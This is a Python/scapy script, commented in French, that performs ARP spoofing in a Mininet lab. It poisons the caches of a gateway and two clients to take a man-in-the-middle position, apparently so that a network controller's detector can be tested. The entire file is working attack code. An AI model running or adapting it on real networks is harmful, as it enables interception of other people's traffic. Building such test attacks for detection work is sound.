#!/usr/bin/env python3
"""Empoisonnement du cache ARP (ARP spoofing) dans le sous-réseau 2.

Attaque de couche 2, donc limitée à un seul sous-réseau. L'attaquant
(10.0.2.66) se fait passer pour la passerelle r1 (10.0.2.1) auprès des
clients, et pour les clients auprès de r1. Les deux cibles mettent alors
à jour leur cache ARP avec la MAC de l'attaquant, qui reçoit leur trafic :
c'est une position d'homme du milieu (MITM).

Le but ici est de produire le symptôme que le contrôleur devra repérer :
des réponses ARP où une même IP (celle de r1) est annoncée avec une MAC
différente de la vraie. Tout se passe dans le réseau simulé par Mininet.

Usage (depuis la console Mininet) :
    attaquant python3 /app/attaques/arp_spoof.py --duree 20
"""
import argparse
import sys
import time

from scapy.all import ARP, Ether, get_if_hwaddr, sendp

PASSERELLE = "10.0.2.1"           # r1, côté sous-réseau 2
CLIENTS = ["10.0.2.11", "10.0.2.12"]  # client1 et client2
INTERFACE = "attaquant-eth0"


def reponse_arp(ip_cible, mac_cible, ip_usurpee, mac_source):
    """Fabrique une réponse ARP qui attribue ip_usurpee à mac_source."""
    # op=2 : réponse ARP. psrc = l'IP qu'on usurpe, hwsrc = notre MAC.
    paquet = ARP(op=2, psrc=ip_usurpee, hwsrc=mac_source,
                 pdst=ip_cible, hwdst=mac_cible)
    # Diffusion Ethernet : pas besoin de connaître la vraie MAC des cibles
    return Ether(src=mac_source, dst="ff:ff:ff:ff:ff:ff") / paquet


def main():
    ap = argparse.ArgumentParser(description="ARP spoofing (sous-réseau 2)")
    ap.add_argument("--duree", type=int, default=20, help="durée en secondes")
    ap.add_argument("--intervalle", type=float, default=2.0,
                    help="secondes entre deux salves")
    args = ap.parse_args()

    ma_mac = get_if_hwaddr(INTERFACE)
    print(f"Attaquant {ma_mac} sur {INTERFACE}")
    print(f"Usurpation de la passerelle {PASSERELLE} auprès de {CLIENTS}")

    # On prévient les cibles qu'on parlera pour la passerelle ET pour elles,
    # pour intercepter les deux sens du trafic (MITM complet).
    paquets = []
    for client in CLIENTS:
        paquets.append(reponse_arp(client, "ff:ff:ff:ff:ff:ff",
                                   PASSERELLE, ma_mac))
        paquets.append(reponse_arp(PASSERELLE, "ff:ff:ff:ff:ff:ff",
                                   client, ma_mac))

    fin = time.time() + args.duree
    salves = 0
    try:
        while time.time() < fin:
            sendp(paquets, iface=INTERFACE, verbose=False)
            salves += 1
            print(f"  salve {salves} envoyée ({len(paquets)} paquets ARP)")
            time.sleep(args.intervalle)
    except KeyboardInterrupt:
        pass
    print(f"Terminé : {salves} salves envoyées.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
